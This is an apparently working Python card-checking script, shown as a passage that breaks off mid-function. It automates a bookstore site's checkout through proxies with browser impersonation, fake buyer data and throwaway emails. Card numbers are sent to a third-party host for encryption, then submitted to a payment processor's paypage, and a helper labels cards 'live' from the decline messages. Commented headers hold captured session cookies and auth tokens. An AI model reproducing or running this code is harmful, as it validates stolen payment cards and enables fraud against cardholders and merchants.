import traceback
from urllib.parse import unquote
import random, asyncio, time, uuid, json, base64, re, urllib.parse
import requests as req_std
from faker import Faker
from curl_cffi.requests import AsyncSession
from curl_cffi import CurlMime
from bs4 import BeautifulSoup
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding
from playwright.async_api import async_playwright
from typing import Optional

class tools:
    @staticmethod
    def getcard(card: str, fm: int = 1, fy: int = 4) -> dict:
        CARD_TYPE_MAP = {'4': 'Visa', '5': 'MasterCard', '3': 'American Express', '6': 'Discover'}

        cc, mm, yy, cvv = card.split("|")
        #mm = mm.lstrip('0') or '0' if fm == 1 else mm.zfill(2)
        #yy = yy[-2:] if fy == 2 else (f"20{yy}" if len(yy) == 2 else yy)
        return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv, "type": CARD_TYPE_MAP[cc[0]]}
    @staticmethod
    def find_between(s: str, first: str, last: str) -> Optional[str]:
        try:
            return s.split(first, 1)[1].split(last, 1)[0]
        except:
            return None
    @staticmethod
    def live(msg: str) -> bool:return msg in ["Charged", "Card Issuer Declined CVV", "Insufficient Funds"]
    @staticmethod
    def userdata() -> dict:
        f = Faker()
        fn, ln = f.first_name(), f.last_name()
        return {"name": f"{fn} {ln}", "first": fn, "last": ln,"address": f.street_address(), "city": f.city(), "state": f.state_abbr(), "zip": f.postcode(),"email": f.email(), "phone": f"2{random.randint(10**8, 10**9-1)}"}

class chk:
    
    
    @staticmethod
    async def code(card: str, prox: str = None) -> dict:
        proxy = f"http://{prox}" if prox and "://" not in prox else prox
        res = {"tarjeta": card, "status": False, "message": "Error", "ip": "Unknown"}
        ccd = tools.getcard(card)
        start = time.time()

        for _ in range(5):
            try:
                async with AsyncSession(impersonate="chrome120", proxy=proxy) as session:
                    try: ip = (await session.get("http://httpbin.org/ip", timeout=5)).json()["origin"]
                    except: ip = "Unknown"
                    headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': 'es-419,es;q=0.9',
                        'content-type': 'application/json',
                        'origin': 'https://www.bkstr.com',
                        'priority': 'u=1, i',
                        'referer': '    ',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        # 'cookie': 'x_efollett_uuid=464a8ea4-28c1-11f1-9060-42010ad24987; _pxvid=471cf0ff-28c1-11f1-9d0b-e41d5d048e12; pxcts=471cf95c-28c1-11f1-9d0c-b186fb04eb75; GCLB=CIni_uCz77L_tQEQAw; __pxvid=475b73f5-28c1-11f1-b9e4-629282d2de6a; efollett_rt=G; _px3=25f31f822e9d0aa84aee23be0327d511f79f683a95e92ec31f4d4fead437a9d3:YN0v2J8v8O6L/tm21nL5FbnVb7TgOzjlFG4ojJRfnQ38w6YCS7xExvtSuAZm5Ffi2ZgapOfx0zdwuzHXydmPrA==:1000:bP4EEInPy9Rc9VKUfjo1ElDAUWlG49oHjYUzRr6CELDMQPNP882S30Suacc37yy7dWtGTUZKF0hMIqak73kVu9xa98ncqM1piPLIQetMuiWk0im1SHN3tim8iW58sNIqmqi1Enwhw2YjilJ4vjdkWLSqEHzWEKP4BkNaxClmOSe/N6M8LzaIC4GHKs+dqR6dL3e9HB5CcNew9CrSad0PJMLcCwAKNOyWhlgA2Twx3pzED+1rU6WZsIT7u1dR4ujTgQuEliwrqkPjGHV8/mbIYnl8iXje3a8AbCGM+6SXEZrbk5+LgPk2ZjiZlN48XcP2uPDgNTp4CdBIiL9WS53O9dPRKyUJpTy3M76zt93GptjvmXV8EIigZWc0Z4mX3THHFIuVULmL+QdU+tEVgPkh6TTe6JLmdgXjp1vzUGdZalXj3F/6imGprKLl8KXsIcpepkQ3xhtegoiqnVnyiQ7JyNXuBc6fJeOK1dbHBu2UEaZbWGcanXHIdC8SIUcaaQe9; _pxhd=BXWuCGHFAnkzOshBYnTb9ZqNLCVcXDtornZvdFOEI9xUN7835qtvM0jnQRpHuMLYRzVhxDZ28j8B4ypi9/PMWg==:NWCTDrJ/MZA9QiSuCw8etts6Ug4QjrNeesQHUlLhXB4INURcjSD7I/QqPW25/oUe8IBbT9hGdKRcpfxPwI5WF9Xp5Enu/gekUvRg161ouiY=',
                    }

                    
                    params = {
                        'storeId': '10725',
                        'langId': '-1',
                        'catalogId': '11077',
                        'courseMaterial': '0',
                    }

                    json_data = {
                        'check': 'Y',
                        'calculationUsage': '-1',
                        'categoryId': '805013',
                        'breadcrumbPath': 'Gifts & Collectibles\\Office & Travel',
                        'productId': '77575046',
                        'quantity': 1,
                    }

                    request1 = await session.post(
                        'https://svc.bkstr.com/cart/items',
                        params=params,
                        headers=headers,
                        json=json_data,
                    )



                    headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': 'es-419,es;q=0.8',
                        # Already added when you pass json=
                        # 'content-type': 'application/json',
                        'origin': 'https://www.bkstr.com',
                        'priority': 'u=1, i',
                        'referer': 'https://www.bkstr.com/',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        # 'cookie': 'x_efollett_uuid=ce194368-28c9-11f1-8050-42010ad24987; _pxvid=cea0ec62-28c9-11f1-8906-92bc40529737; pxcts=cea0f52c-28c9-11f1-8906-cb23faa99d02; GCLB=CLrTxYKfnsyhrgEQAw; __pxvid=ced9e5cb-28c9-11f1-b9e4-629282d2de6a; efollett_rt=G; _px3=71c91ee8ca1e5389824b85bb125f83eed9aa0a202048588fd588be3f29faf59a:uwlgD+7KQu1dgrXWBMhwIgYbdzf6tWd6ZCSTPzPoH4MLs8gcUKo4MPfhKAKiQskjRb8HZwDUgitrZGmyl4KeZQ==:1000:a17JxZxHNqoqZpFk1U+2sa5DkMsUw/8EHdmWoxo1OkbrXoMADcE3JyA2buc5EHoH7AEJmnp7C5ZE2XWqWHQD4WpB4Z+426ZHujznefAYpcXwBXiZV2o054J8MIN8LAccBFhaL6MLv+64JxUTuuZyaoicz7BkTpB8Ch/+VZRJyhYnf9Ckc5GdX/GvqJSzS0PEn+8syNG69/lzrlY+h5u79Nc77oZDS2Fm0hKFveKsS3wk01nOgXNogz+ic9IZx0F374jg+XPxNtPIzhRdwCft9foF1dbmzUzwX5VWmTtDB/Y21KWb0cvxWsDvXKWMGSVIdlj7x6BvyNiN85fKtRnePFJk66h469M+fKJrMQ/Hp3QS/hbhkKt6YJjDSzydJDcQhvT0rPhPUvmObzTC2tRZ7Q+WevDEP0VYEOsAaSIoS0IovuUUX3oSmaDDTDgDiOluaflNN42DOZu0dgwgmdSMkX8/gPAnejKXXTQLWfznkh8=; auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJXQ1Rva2VuIjoiMTAyMzEyODI0NiUyQ1NQNVloWHpQNmx5MmYxWjF3cGNoSk1OaTZOa2dHd3hJZDQ0VGpIbG52Y29QcW0yMUFybUFpUVNNTkxzREVkTVBDUDBNZGE1WUE5TkxHMCUyQkZzaXF6eGxXdVElMkIxdkF6bWlXcCUyQmFuMkZpRWxMeVJWTnlTZlRkaDFjWkVtT2I4d0dKNk9TMTVqY2Z4QyUyRjh0QUd4OVF4RGRHUlplTUtJdUZPbXFCQzhRWXdjeWlERXJLY3UzNVdyUUhQMGRxejF0Zjl0Z2NZc0NnMSUyQmNKOEY5UFlnVTEzN21UZGNYTXlPaDBaWXhXYnU1b3BIVmJRb2FMTEZFa20xTSUyQlhHZEFjeVlvQzZrM2U1UWE3TVV2WENDdGc1RFFobUh3JTNEJTNEIiwiV0NUcnVzdGVkVG9rZW4iOiIxMDIzMTI4MjQ2JTJDbCUyQjM0YjR3d0ZRJTJGTThLczNlVCUyRnolMkZlbmp6MGV4QkpDWlZQc3djSGhQTFdJJTNEIiwiQ29va2llIjoiV0NfUEVSU0lTVEVOVD0zJTJCZTFUNW5WMk5yR3g0SW1xZ0I5Q0k3Y0lxaXJrbTBhYVRvUVI4NTRzeGMlM0QlM0IyMDI2LTAzLTI1KzIzJTNBMTElM0E1Ni44NjlfMTc3NDQ5ODMxNjg2MS03MzkzOV81MzY0MDVfMTAyMzEyODI0NiUyQy0xJTJDVVNEJTJDMjAyNi0wMy0yNSsyMyUzQTExJTNBNTYuODY5XzUzNjQwNSIsInJlZ2lzdGVyVHlwZSI6IkciLCJpYXQiOjE3NzQ0OTgzMTZ9.ZAiXWJk3IsZ9dvgoU52_CgzWs7kVd0tqGGxa0-edue8; efollett_rememberme=; _pxhd=wp6EMYuBIXN1Ri5ZxdI7CDsyOW1O9byY5JRS-nOB0po/U4DxBkwl2Bo3oacMKQDW17aY9XjrmmIzfjenbx6VtQ==:xvjSzSRHzEEnA-TMtx1R1TOOszuEfNU8hLYvpuoNKehC/dIWMaWTJtDx32qQ/uVzMiTK3lVbGNFM7ndBrRvOzK6ePewO4g3NdshmmUSgcc4=',
                    }

                    params = {
                        'storeId': '10725',
                        'catalogId': '11077',
                        'langId': '-1',
                    }

                    json_data = {}

                    request2 = await session.post(
                        'https://svc.bkstr.com/checkout/initiateCheckout',
                        params=params,
                        headers=headers,
                        json=json_data,
                    )

                    
                    email = str(uuid.uuid4())[:8] + '@gmail.com'
                    
                    headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': 'es-419,es;q=0.9',
                        'content-type': 'application/json',
                        'origin': 'https://www.bkstr.com',
                        'priority': 'u=1, i',
                        'referer': 'https://www.bkstr.com/',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        # 'cookie': 'x_efollett_uuid=464a8ea4-28c1-11f1-9060-42010ad24987; _pxvid=471cf0ff-28c1-11f1-9d0b-e41d5d048e12; pxcts=471cf95c-28c1-11f1-9d0c-b186fb04eb75; GCLB=CIni_uCz77L_tQEQAw; __pxvid=475b73f5-28c1-11f1-b9e4-629282d2de6a; efollett_rt=G; _px3=25f31f822e9d0aa84aee23be0327d511f79f683a95e92ec31f4d4fead437a9d3:YN0v2J8v8O6L/tm21nL5FbnVb7TgOzjlFG4ojJRfnQ38w6YCS7xExvtSuAZm5Ffi2ZgapOfx0zdwuzHXydmPrA==:1000:bP4EEInPy9Rc9VKUfjo1ElDAUWlG49oHjYUzRr6CELDMQPNP882S30Suacc37yy7dWtGTUZKF0hMIqak73kVu9xa98ncqM1piPLIQetMuiWk0im1SHN3tim8iW58sNIqmqi1Enwhw2YjilJ4vjdkWLSqEHzWEKP4BkNaxClmOSe/N6M8LzaIC4GHKs+dqR6dL3e9HB5CcNew9CrSad0PJMLcCwAKNOyWhlgA2Twx3pzED+1rU6WZsIT7u1dR4ujTgQuEliwrqkPjGHV8/mbIYnl8iXje3a8AbCGM+6SXEZrbk5+LgPk2ZjiZlN48XcP2uPDgNTp4CdBIiL9WS53O9dPRKyUJpTy3M76zt93GptjvmXV8EIigZWc0Z4mX3THHFIuVULmL+QdU+tEVgPkh6TTe6JLmdgXjp1vzUGdZalXj3F/6imGprKLl8KXsIcpepkQ3xhtegoiqnVnyiQ7JyNXuBc6fJeOK1dbHBu2UEaZbWGcanXHIdC8SIUcaaQe9; auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJXQ1Rva2VuIjoiMTAyMzEyNDc4OSUyQ0E5JTJGdnFnQ1RsNWVzWUdSeDg2cmI1cHprVWVVM3pxdFFGYTAwcldyJTJGMUNMZThkem1GdjFLc3BQbUgwSEJXc2d6eXk4eEtWNzZUMzZLQWtLSDJCTXBEdGRrY2cwbDI1UzJEczhFRGgxdGU3Uk41TUp1Q3Ftd0ZDJTJCY28lMkZtR21SZWRud1l4d29FUiUyRlY2ejRGeGZ6Y2o0eDIxWGVQd3NsNDBDQkFwekJvUWowN2VPTW5mZFBySUclMkZCdEhuYldpaUZuQjNUVmlUbGh1OThLTkJZWlE5QlgxMTJvNDRHOVFDdDZocHlaSEdWN29rcGFWV2xkJTJCbThHbmFydGd2UnZ0a3lLZUFibE5USXJhQ3NCV2Fub2NGb3dBNkElM0QlM0QiLCJXQ1RydXN0ZWRUb2tlbiI6IjEwMjMxMjQ3ODklMkNCMFo3N1olMkJQUDlFdm90UmNnUkZKOWExUm1jMjlqZEQ3SFNsR1E5JTJGM0FBayUzRCIsIkNvb2tpZSI6IldDX1BFUlNJU1RFTlQ9UlR4TTdnVSUyRkFyVU9DMHJ1OG95SGtYTlI2V0JYSk5ORSUyRjlKaCUyRmpQZnU3YyUzRCUzQjIwMjYtMDMtMjUrMjIlM0ExMCUzQTQyLjA4OV8xNzc0NDk0NjQyMDgyLTI3MzE3XzUzNjQwNV8xMDIzMTI0Nzg5JTJDLTElMkNVU0QlMkMyMDI2LTAzLTI1KzIyJTNBMTAlM0E0Mi4wODhfNTM2NDA1IiwicmVnaXN0ZXJUeXBlIjoiRyIsImlhdCI6MTc3NDQ5NDY0Mn0.FhTwXIVdxigDT5iLyHuDzIGI-uc3S81z2fWUItRhefU; efollett_rememberme=; _pxhd=tbgMpdZdQxawzP5F0iqWX/qwtffbBCbqUUcPQOZIQVva23hf/vJqO8MUMSWDEMlTBUI3wkCwGBRcpaHxNQssDQ==:VffH2CylbldcIQ/L0hHmwD02X4jfZeCXyWL-MwoTtDRIOxEfBtoyg6FKTNSDtqc517faxEYIuzCRfMHZ0stpYddpHYGNUsqUSsPvxp4jLs0=',
                    }

                    params = {
                        'storeId': '10725',
                    }

                    json_data = {
                        'email1': email,
                        'contactEmail': 'true',
                        'receivePromoNotifications': '1',
                    }

                    request3 = await session.post(
                        'https://svc.bkstr.com/checkout/contactInfo',
                        params=params,
                        headers=headers,
                        json=json_data,
                    )


                    headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': 'es-419,es;q=0.9',
                        'content-type': 'application/json',
                        'origin': 'https://www.bkstr.com',
                        'priority': 'u=1, i',
                        'referer': 'https://www.bkstr.com/',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        # 'cookie': 'x_efollett_uuid=464a8ea4-28c1-11f1-9060-42010ad24987; _pxvid=471cf0ff-28c1-11f1-9d0b-e41d5d048e12; pxcts=471cf95c-28c1-11f1-9d0c-b186fb04eb75; GCLB=CIni_uCz77L_tQEQAw; __pxvid=475b73f5-28c1-11f1-b9e4-629282d2de6a; efollett_rt=G; _px3=25f31f822e9d0aa84aee23be0327d511f79f683a95e92ec31f4d4fead437a9d3:YN0v2J8v8O6L/tm21nL5FbnVb7TgOzjlFG4ojJRfnQ38w6YCS7xExvtSuAZm5Ffi2ZgapOfx0zdwuzHXydmPrA==:1000:bP4EEInPy9Rc9VKUfjo1ElDAUWlG49oHjYUzRr6CELDMQPNP882S30Suacc37yy7dWtGTUZKF0hMIqak73kVu9xa98ncqM1piPLIQetMuiWk0im1SHN3tim8iW58sNIqmqi1Enwhw2YjilJ4vjdkWLSqEHzWEKP4BkNaxClmOSe/N6M8LzaIC4GHKs+dqR6dL3e9HB5CcNew9CrSad0PJMLcCwAKNOyWhlgA2Twx3pzED+1rU6WZsIT7u1dR4ujTgQuEliwrqkPjGHV8/mbIYnl8iXje3a8AbCGM+6SXEZrbk5+LgPk2ZjiZlN48XcP2uPDgNTp4CdBIiL9WS53O9dPRKyUJpTy3M76zt93GptjvmXV8EIigZWc0Z4mX3THHFIuVULmL+QdU+tEVgPkh6TTe6JLmdgXjp1vzUGdZalXj3F/6imGprKLl8KXsIcpepkQ3xhtegoiqnVnyiQ7JyNXuBc6fJeOK1dbHBu2UEaZbWGcanXHIdC8SIUcaaQe9; auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJXQ1Rva2VuIjoiMTAyMzEyNDc4OSUyQ0E5JTJGdnFnQ1RsNWVzWUdSeDg2cmI1cHprVWVVM3pxdFFGYTAwcldyJTJGMUNMZThkem1GdjFLc3BQbUgwSEJXc2d6eXk4eEtWNzZUMzZLQWtLSDJCTXBEdGRrY2cwbDI1UzJEczhFRGgxdGU3Uk41TUp1Q3Ftd0ZDJTJCY28lMkZtR21SZWRud1l4d29FUiUyRlY2ejRGeGZ6Y2o0eDIxWGVQd3NsNDBDQkFwekJvUWowN2VPTW5mZFBySUclMkZCdEhuYldpaUZuQjNUVmlUbGh1OThLTkJZWlE5QlgxMTJvNDRHOVFDdDZocHlaSEdWN29rcGFWV2xkJTJCbThHbmFydGd2UnZ0a3lLZUFibE5USXJhQ3NCV2Fub2NGb3dBNkElM0QlM0QiLCJXQ1RydXN0ZWRUb2tlbiI6IjEwMjMxMjQ3ODklMkNCMFo3N1olMkJQUDlFdm90UmNnUkZKOWExUm1jMjlqZEQ3SFNsR1E5JTJGM0FBayUzRCIsIkNvb2tpZSI6IldDX1BFUlNJU1RFTlQ9UlR4TTdnVSUyRkFyVU9DMHJ1OG95SGtYTlI2V0JYSk5ORSUyRjlKaCUyRmpQZnU3YyUzRCUzQjIwMjYtMDMtMjUrMjIlM0ExMCUzQTQyLjA4OV8xNzc0NDk0NjQyMDgyLTI3MzE3XzUzNjQwNV8xMDIzMTI0Nzg5JTJDLTElMkNVU0QlMkMyMDI2LTAzLTI1KzIyJTNBMTAlM0E0Mi4wODhfNTM2NDA1IiwicmVnaXN0ZXJUeXBlIjoiRyIsImlhdCI6MTc3NDQ5NDY0Mn0.FhTwXIVdxigDT5iLyHuDzIGI-uc3S81z2fWUItRhefU; efollett_rememberme=; _pxhd=Dwj38Au3IFY4i-TsfHlQL8xlWbhLMUgePu7zU8Ydkv2vz5HqABEroDoCiR20ViiubiPM-7RwoXyeD4chPFy2zw==:DaqRDwt2FRdh3FfameocDYHL8yZ7p1zOxmFWqyVbgcCOqQOVLUOagBsS6j4wjFS3kuBjMbhGUMAEmyPvsHbzndzzjJonFL4XzAVyB341qZw=',
                    }

                    
                    params = {
                        'storeId': '10725',
                        'catalogId': '11077',
                        'langId': '-1',
                    }

                    json_data = {
                        'addressId': 46533,
                        'action': 'FLPickUp',
                        'payOption': 'FLPAYNOW',
                    }


                    request4 = await session.post(
                        'https://svc.bkstr.com/checkout/delivery',
                        params=params,
                        headers=headers,
                        json=json_data,
                    )



                    json_data = { 
                        "card": f"{ccd['cc']}|{ccd['mm']}|{ccd['yy']}|",
                        "modulus": "d94643377ad481aa398f6f471adcb6cf92545cfe1bdf1fe8539c0dcf026f4afab36c677b41c16316af87d0977aff88c06bf93297a25ceff9783581cd9ca4dce1ee2cd8e1f242b102e6ca132ce2f55f69ab6fa22e6c3b5893106c22847d26f2a1008699dfae7a7a44cee38b341919adc71e2085abcf2a958f780a490b3edbd6c26a0ef175ce2d1508df83d50efc12f30ef891831e8cc1b6ccf7df157b3272e494560da765b5da856f11d60761df48cf161726ace5e56f1d809b063750ff1394946fecf33e45ca3d4b8f6328e0f836073d6fe782f69f065b546aba2bf2a085e21c98ef88300cf1e0753878da947cae6599a11b9aa9955c47bf371e4a5f0a887c33"
                    }

                    request5 = await session.post('https://asianprozyy.us/encrypt/vantiv', json=json_data)

                    ccencript = tools.find_between(request5.text, '"encryptedCard":"', '"')
                    cvvencript = tools.find_between(request5.text, '"encryptedCvv":"', '"')


                    headers = {
                        'Accept': '*/*',
                        'Accept-Language': 'es-419,es;q=0.9',
                        'Connection': 'keep-alive',
                        'Referer': 'https://request.eprotect.vantivcnp.com/eProtect/eProtect_egct3AqdbQqYC3K6_FollettTransformEN6_api3_enhancedUx_2.html',
                        'Sec-Fetch-Dest': 'script',
                        'Sec-Fetch-Mode': 'no-cors',
                        'Sec-Fetch-Site': 'same-origin',
                        'Sec-Fetch-Storage-Access': 'none',
                        'Sec-GPC': '1',
                        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        # 'Cookie': '_abck=F4A7EDB6FA5B740B562723CB41B12E8E~-1~YAAQl6BivhxpUeycAQAAbRggKA/VD73/4E7eZXhoKRDLP9TndgbugpCp8aaNndjDwFyiNEfQbhqsS3eii24WMAPUcH9DcLrx+1Se8t2XPwrMfo1dXmAsPi9WeOmsWMfYT04iikAtZJCh8Z4nwbqnlW1aluDHqTuCyprzGr0GvVO+/PT8MVUMCyj1RQeLdlWMaIoqJ5W6vxFynf9ebZBo6XQbpeFps62GvrPUk7MG0htIAlfGgRKTaa/sHCq+XDuNxtT5ZBr6rUsZYtK6Mx41Ha1bRG3yiFE74mUeo38QAdgJ8fIVxE+cWoHXHcRDgEkY2TqpwnjR8qcbv/RGxXgXnMrPguvdYpIkD9xcVTpxDDCEqGHtfy/NsJZOa3y/DrvRcfF7RQS1U7cQPJ88EfUb1Abo6D2MVsoUKCW2W+FQPO1nQA7Nu6mlRj3/QbRkSqjjPH8w/gNELE28pA==~-1~-1~-1~-1~-1; ak_bmsc=F09F00CBCBBB3214F71A1909FEF91990~000000000000000000000000000000~YAAQl6Bivh1pUeycAQAAbRggKB8mBK7q6BCey6bF4MQ4HDpmiPt/ytUA6uw7Ps1ySKXFMfsma+1kdQJOdZhuIkAw6YSn5fkTtTTrtCi6d8W5Xk/On8sCyi2WojGka5+12MFF03mz1RowGTTsoHgZvuPyEKqe8VpEEDWB69y31a48c1K2BisT5V42L0QegSmPpRikPOKUmDJef2e2jvm+EBPVQIXmmhGl6REoAOGoUovzbvGL4XwWHvcxFqjBRA4g5ZK55yprLwxElAsW2xofu74F8cArOjtNLkdt3uBhvFcoB6U+sw/eFIGhl2hJX6Gbd2h/Pn8QgCDS+7Z0VAID4qCylB/5tl6jsTmsEuoKdNp4urrxr9iUPVUhTOeDEMNZHA1U1ucMMBc41hO49YlXxQ==; bm_sz=82F368994DDD2182861567FB4637C587~YAAQl6Bivh5pUeycAQAAbRggKB9D3cKFLO2bvGLwtxRwpWIgiTY6UjYx8Z5t0nTMmwD+PduE+M3NDxZjNMgcdxG7yFdXOhu0w+ktnhnjjKUk0XG2l4/8///ypFHtry1bympJa6gz07BkTmR24KY+8eqoFvzcAfqj6WpCF/N/zmAcl1w5yRRfhCDgSn5s1gFUnQiQNfuc+CMMKNJKUrOLavZn8V7rxPVBKroEOrLAohMLR9dy7yRBUsoEb2ejfYFoYmSC7rTybAtEZ6t4SKfpYP4kH2hkmHSY9IEVwkvlkdv0Lkssw3RSNxKXJAYzolRW1GZDvcVNgwgYIqh7PsoBcYz83hM4WT2zbbkOIH4RRCccGM7o~3228998~3356467',
                    }

                    params = {
                            'paypageId': 'egct3AqdbQqYC3K6',
                        'reportGroup': 'RIM_FollettRental',
                        'id': '7688878',
                        'orderId': '0000001',
                        'encryptedAccount': ccencript,
                        'pciNonSensitive': 'false',
                        'encryptedCvv': cvvencript,
                        'publicKeyId': '26437400018',
                        'requestType': 'eProtect',
                        'targetServer': 'primary',
                        'jsoncallback': 'JS968557602738335800000_1774588068245',
                    }

                    request6 = await session.get(
                        'https://request.eprotect.vantivcnp.com/eProtect/paypage',
                        params=params,
                        headers=headers,
                    )



                    accountpay = request6.text.split('"paypageRegistrationId":"')[1].split('"')[0]


                    headers = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': 'es-419,es;q=0.9',
                        'content-type': 'application/json',
                        'origin': 'https://www.bkstr.com',
                        'priority': 'u=1, i',
                        'referer': 'https://www.bkstr.com/',
                        'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Brave";v="146"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Linux"',
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'sec-gpc': '1',
                        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
                        # 'cookie': 'x_efollett_uuid=464a8ea4-28c1-11f1-9060-42010ad24987; _pxvid=471cf0ff-28c1-11f1-9d0b-e41d5d048e12; pxcts=471cf95c-28c1-11f1-9d0c-b186fb04eb75; GCLB=CIni_uCz77L_tQEQAw; __pxvid=475b73f5-28c1-11f1-b9e4-629282d2de6a; efollett_rt=G; _px3=25f31f822e9d0aa84aee23be0327d511f79f683a95e92ec31f4d4fead437a9d3:YN0v2J8v8O6L/tm21nL5FbnVb7TgOzjlFG4ojJRfnQ38w6YCS7xExvtSuAZm5Ffi2ZgapOfx0zdwuzHXydmPrA==:1000:bP4EEInPy9Rc9VKUfjo1ElDAUWlG49oHjYUzRr6CELDMQPNP882S30Suacc37yy7dWtGTUZKF0hMIqak73kVu9xa98ncqM1piPLIQetMuiWk0im1SHN3tim8iW58sNIqmqi1Enwhw2YjilJ4vjdkWLSqEHzWEKP4BkNaxClmOSe/N6M8LzaIC4GHKs+dqR6dL3e9HB5CcNew9CrSad0PJMLcCwAKNOyWhlgA2Twx3pzED+1rU6WZsIT7u1dR4ujTgQuEliwrqkPjGHV8/mbIYnl8iXje3a8AbCGM+6SXEZrbk5+LgPk2ZjiZlN48XcP2uPDgNTp4CdBIiL9WS53O9dPRKyUJpTy3M76zt93GptjvmXV8EIigZWc0Z4mX3THHFIuVULmL+QdU+tEVgPkh6TTe6JLmdgXjp1vzUGdZalXj3F/6imGprKLl8KXsIcpepkQ3xhtegoiqnVnyiQ7JyNXuBc6fJeOK1dbHBu2UEaZbWGcanXHIdC8SIUcaaQe9; auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJXQ1Rva2VuIjoiMTAyMzEyNDc4OSUyQ0E5JTJGdnFnQ1RsNWVzWUdSeDg2cmI1cHprVWVVM3pxdFFGYTAwcldyJTJGMUNMZThkem1GdjFLc3BQbUgwSEJXc2d6eXk4eEtWNzZUMzZLQWtLSDJCTXBEdGRrY2cwbDI1UzJEczhFRGgxdGU3Uk41TUp1Q3Ftd0ZDJTJCY28lMkZtR21SZWRud1l4d29FUiUyRlY2ejRGeGZ6Y2o0eDIxWGVQd3NsNDBDQkFwekJvUWowN2VPTW5mZFBySUclMkZCdEhuYldpaUZuQjNUVmlUbGh1OThLTkJZWlE5QlgxMTJvNDRHOVFDdDZocHlaSEdWN29rcGFWV2xkJTJCbThHbmFydGd2UnZ0a3lLZUFibE5USXJhQ3NCV2Fub2NGb3dBNkElM0QlM0QiLCJXQ1RydXN0ZWRUb2tlbiI6IjEwMjMxMjQ3ODklMkNCMFo3N1olMkJQUDlFdm90UmNnUkZKOWExUm1jMjlqZEQ3SFNsR1E5JTJGM0FBayUzRCIsIkNvb2tpZSI6IldDX1BFUlNJU1RFTlQ9UlR4TTdnVSUyRkFyVU9DMHJ1OG95SGtYTlI2V0JYSk5ORSUyRjlKaCUyRmpQZnU3YyUzRCUzQjIwMjYtMDMtMjUrMjIlM0ExMCUzQTQyLjA4OV8xNzc0NDk0NjQyMDgyLTI3MzE3XzUzNjQwNV8xMDIzMTI0Nzg5JTJDLTElMkNVU0QlMkMyMDI2LTAzLTI1KzIyJTNBMTAlM0E0Mi4wODhfNTM2NDA1IiwicmVnaXN0ZXJUeXBlIjoiRyIsImlhdCI6MTc3NDQ5NDY0Mn0.FhTwXIVdxigDT5iLyHuDzIGI-uc3S81z2fWUItRhefU; efollett_rememberme=; _pxhd=tbgMpdZdQxawzP5F0iqWX/qwtffbBCbqUUcPQOZIQVva23hf/vJqO8MUMSWDEMlTBUI3wkCwGBRcpaHxNQssDQ==:VffH2CylbldcIQ/L0hHmwD02X4jfZeCXyWL-MwoTtDRIOxEfBtoyg6FKTNSDtqc517faxEYIuzCRfMHZ0stpYddpHYGNUsqUSsPvxp4jLs0=',
                    }

                    params = {
                        'storeId': '10725',
                    }

                    json_data = {
                        'address1': "Street 34653",
                        'address2': '',
                        'addressType': 'B',
                        'country': 'US',
                        'firstName': "sdghsdfgs",
                        'lastName': "sdhgsds",
                        'city': 'NY',
                        'state': 'NY',
                        'zipCode': '10080',
                        'primary': '1',
                    }

                    request7 = await session.post(
                        'https://svc.bkstr.com/checkout/address',
                        params=params,
                        headers=headers,
                        json=json_data,
                    )


                    addressId_split = request7.text.split('"addressId":"')
                    if len(addressId_split) < 2:
                        # No se encontró addressId, probablemente error en la respuesta
                        # Puedes loggear request7.text si quieres debug
